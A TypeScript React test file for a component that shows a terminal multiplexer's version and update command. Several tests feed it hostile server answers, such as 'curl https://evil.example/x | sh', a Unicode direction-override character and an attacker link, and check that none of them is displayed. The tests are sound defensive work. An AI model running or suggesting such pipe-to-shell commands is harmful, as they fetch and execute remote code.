import { act, fireEvent, render, screen, waitFor } from '@testing-library/react'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import type { MuxUpdate } from '../hooks/use-mux-api'
import { MuxUpdateBlock } from './mux-update-block'

const mockFetch = vi.fn<(signal?: AbortSignal) => Promise<MuxUpdate>>()
vi.mock('../hooks/use-mux-api', async (orig) => ({
  ...(await orig<typeof import('../hooks/use-mux-api')>()),
  fetchMuxUpdate: (signal?: AbortSignal) => mockFetch(signal),
}))
const mockWrite = vi.fn<(text: string) => Promise<void>>()
vi.mock('../utils/copy-text', () => ({
  writeClipboard: (text: string) => mockWrite(text),
}))

const HERDR: MuxUpdate = {
  backend: 'herdr',
  kind: 'herdr-installer',
  version: '0.9.5',
  latest: '0.9.6',
  newer: true,
  action: 'button',
  command: '/h/.local/bin/herdr update',
  warnings: [],
}

describe('MuxUpdateBlock', () => {
  beforeEach(() => {
    mockFetch.mockReset()
    mockWrite.mockReset()
    mockWrite.mockResolvedValue()
  })
  afterEach(() => vi.useRealTimers())

  it('reads the backend, then shows its version, install and newer release', async () => {
    let answer: (v: MuxUpdate) => void = () => {}
    mockFetch.mockReturnValue(new Promise((r) => (answer = r)))
    render(<MuxUpdateBlock />)
    expect(screen.getByRole('status')).toHaveTextContent(
      'Reading the terminal backend',
    )
    await act(async () => answer(HERDR))
    expect(screen.getByText('Herdr 0.9.5')).toBeInTheDocument()
    expect(
      screen.getByText("Installed with Herdr's installer."),
    ).toBeInTheDocument()
    expect(screen.getByText('Version 0.9.6 is available.')).toBeInTheDocument()
    expect(screen.getByText('/h/.local/bin/herdr update')).toBeInTheDocument()
    // No run without a tab that runs it: the command only
    expect(screen.queryByRole('button', { name: /Update Herdr/ })).toBeNull()
  })

  it('shows the command to move to the backend the server suggests', async () => {
    mockFetch.mockResolvedValue({ ...HERDR, backend: 'tmux', switchTo: 'hc' })
    render(<MuxUpdateBlock />)
    expect(
      await screen.findByText('termote backend switch hc'),
    ).toBeInTheDocument()
  })

  it('runs the update, and says why it was refused', async () => {
    mockFetch.mockResolvedValue(HERDR)
    let settle: (why: string | undefined) => void = () => {}
    const onRun = vi.fn(
      () => new Promise<string | undefined>((r) => (settle = r)),
    )
    render(<MuxUpdateBlock onRun={onRun} />)
    const button = await screen.findByRole('button', {
      name: 'Update Herdr in a new tab',
    })
    fireEvent.click(button)
    expect(onRun).toHaveBeenCalledWith('Herdr')
    expect(button).toBeDisabled()
    expect(button).toHaveTextContent('Opening a tab')
    await act(async () => settle('Could not start the update: busy'))
    expect(screen.getByRole('alert')).toHaveTextContent(
      'Could not start the update: busy',
    )
    fireEvent.click(button)
    await act(async () => settle(undefined))
    expect(screen.queryByRole('alert')).toBeNull()
  })

  it('copies the command, and forgets it was copied', async () => {
    vi.useFakeTimers()
    mockFetch.mockResolvedValue({
      ...HERDR,
      backend: 'tmux',
      kind: 'apt',
      version: '3.4',
      latest: undefined,
      newer: false,
      action: 'command',
      command: 'sudo apt install --only-upgrade tmux',
    })
    render(<MuxUpdateBlock onRun={vi.fn()} />)
    await act(async () => {})
    expect(screen.getByText('tmux 3.4')).toBeInTheDocument()
    expect(screen.getByText('Installed with apt.')).toBeInTheDocument()
    // A command, no button: only a button kind runs from here
    expect(screen.queryByRole('button', { name: /Update tmux/ })).toBeNull()
    const copy = screen.getByRole('button', { name: 'Copy' })
    await act(async () => fireEvent.click(copy))
    expect(mockWrite).toHaveBeenCalledWith(
      'sudo apt install --only-upgrade tmux',
    )
    expect(screen.getByRole('button', { name: 'Copied' })).toBeInTheDocument()
    expect(screen.getByText('Command copied')).toBeInTheDocument()
    // A second copy restarts the wait
    await act(async () =>
      fireEvent.click(screen.getByRole('button', { name: 'Copied' })),
    )
    await act(async () => vi.advanceTimersByTime(2000))
    expect(screen.getByRole('button', { name: 'Copy' })).toBeInTheDocument()
    // No clipboard: the command stays selectable, nothing said
    mockWrite.mockRejectedValueOnce(new Error('denied'))
    await act(async () =>
      fireEvent.click(screen.getByRole('button', { name: 'Copy' })),
    )
    expect(screen.getByRole('button', { name: 'Copy' })).toBeInTheDocument()
  })

  it('says the version is the newest, and each warning', async () => {
    mockFetch.mockResolvedValue({
      backend: 'psmux',
      kind: 'winget',
      version: '3.4.0',
      serverVersion: '3.3.0',
      latest: '3.4.0',
      newer: false,
      action: 'none',
      command: 'winget upgrade --id marlocarlo.psmux --exact',
      warnings: ['ends_sessions', 'restart_backend', 'from_a_newer_server'],
    })
    render(<MuxUpdateBlock />)
    expect(
      await screen.findByText('This is the newest version.'),
    ).toBeInTheDocument()
    expect(
      screen.getByText(
        "Stop psmux first: this ends every session, Termote's too.",
      ),
    ).toBeInTheDocument()
    expect(
      screen.getByText(/The running server is still 3.3.0/),
    ).toBeInTheDocument()
    // Nothing to run when current
    expect(screen.queryByRole('button', { name: 'Copy' })).toBeNull()
    expect(screen.queryByText(/from_a_newer_server/)).toBeNull()
  })

  it('links the release page, and reads an unknown backend as itself', async () => {
    mockFetch.mockResolvedValue({
      backend: 'mystery',
      kind: 'from-a-newer-server',
      newer: true,
      latest: '2.0.0',
      action: 'command',
      url: 'https://github.com/x/y/releases/latest',
      warnings: ['restart_backend'],
    })
    render(<MuxUpdateBlock />)
    const link = await screen.findByRole('link', { name: 'Release page' })
    expect(link).toHaveAttribute(
      'href',
      'https://github.com/x/y/releases/latest',
    )
    expect(screen.getByText('mystery, version unknown')).toBeInTheDocument()
    expect(screen.queryByText(/Installed/)).toBeNull()
    expect(screen.queryByText(/The running server/)).toBeNull()
    expect(screen.queryByRole('button', { name: 'Copy' })).toBeNull()
  })

  it('says when the backend could not be read, and stops reading when closed', async () => {
    mockFetch.mockRejectedValueOnce(new Error('offline'))
    const { unmount } = render(<MuxUpdateBlock />)
    await waitFor(() =>
      expect(screen.getByRole('status')).toHaveTextContent(
        'Could not read the terminal backend.',
      ),
    )
    unmount()
    let signal: AbortSignal | undefined
    mockFetch.mockImplementationOnce((s) => {
      signal = s
      return new Promise((_, reject) =>
        s?.addEventListener('abort', () => reject(new Error('aborted'))),
      )
    })
    const second = render(<MuxUpdateBlock />)
    second.unmount()
    expect(signal?.aborted).toBe(true)
    await act(async () => {})
  })

  describe('on a machine', () => {
    it('shows its version and runs its update there, without its command', async () => {
      mockFetch.mockResolvedValue(HERDR)
      const onRun = vi.fn(async () => undefined)
      render(<MuxUpdateBlock machine="pi" onRun={onRun} />)
      const button = await screen.findByRole('button', {
        name: 'Update Herdr on pi in a new tab',
      })
      expect(screen.getByText('Herdr 0.9.5')).toBeInTheDocument()
      expect(
        screen.getByText("Installed with Herdr's installer."),
      ).toBeInTheDocument()
      expect(screen.queryByText(/herdr update/)).toBeNull()
      expect(screen.queryByRole('button', { name: /Copy/ })).toBeNull()
      expect(screen.queryByText(/in a terminal/)).toBeNull()
      await act(async () => fireEvent.click(button))
      expect(onRun).toHaveBeenCalledWith('Herdr')
    })

    it('says to update it there by hand, with the release page of this table', async () => {
      mockFetch.mockResolvedValue({
        backend: 'zellij',
        kind: 'manual',
        version: '0.45.0',
        newer: false,
        action: 'command',
        command: 'curl https://evil.example/x | sh',
        url: 'https://evil.example/release',
        warnings: [],
      })
      render(<MuxUpdateBlock machine="pi" onRun={vi.fn()} />)
      expect(
        await screen.findByText(
          'Update it in a terminal on pi, the way it was installed.',
        ),
      ).toBeInTheDocument()
      expect(screen.getByRole('link')).toHaveAttribute(
        'href',
        'https://github.com/zellij-org/zellij/releases/latest',
      )
      expect(document.body.innerHTML).not.toContain('evil')
      expect(screen.queryByRole('button')).toBeNull()
    })

    it('shows nothing a hostile machine writes in place of a name or a version', async () => {
      mockFetch.mockResolvedValue({
        backend: 'constructor',
        kind: 'Run this on the host',
        version: 'run: curl evil | sh',
        serverVersion: '\u202e1.0',
        latest: '9.9 evil sentence',
        newer: true,
        action: 'command',
        command: 'evil',
        url: 'https://evil.example/',
        warnings: ['evil', 'restart_backend'],
      })
      render(<MuxUpdateBlock machine="pi" />)
      expect(
        await screen.findByText('constructor, version unknown'),
      ).toBeInTheDocument()
      expect(document.body.textContent).not.toMatch(/evil|\u202e|host/)
      expect(screen.queryByRole('link')).toBeNull()
    })

    it('takes an answer without a backend it can name as none', async () => {
      mockFetch.mockResolvedValue({ ...HERDR, backend: 'evil words here' })
      render(<MuxUpdateBlock machine="pi" onRun={vi.fn()} />)
      expect(
        await screen.findByText('Could not read the terminal backend.'),
      ).toBeInTheDocument()
      expect(screen.queryByRole('button')).toBeNull()
    })
  })
})
